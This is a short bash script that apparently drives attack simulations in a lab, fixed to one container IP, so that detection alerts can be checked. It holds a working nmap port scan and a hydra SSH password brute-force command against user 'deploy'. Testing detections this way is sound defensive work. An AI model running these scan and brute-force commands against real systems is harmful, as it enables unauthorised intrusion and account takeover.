#!/usr/bin/env bash
# Attack simulations for the lab. The target is fixed to the lab container on purpose.
set -euo pipefail
readonly TARGET=10.77.0.10
case "${1:-help}" in
  scan)        echo "Scanning $TARGET. Expect: One source touching many ports"
               nmap -sT -Pn -n -p 1-200 "$TARGET" ;;
  brute-force) echo "Guessing SSH passwords on $TARGET. Expect: SSH brute force, then SSH login after repeated failures"
               hydra -l deploy -P /opt/passwords.txt -t 4 -f "ssh://$TARGET" ;;
  *)           echo "Usage: docker compose run --rm attacker scan | brute-force" ;;
esac
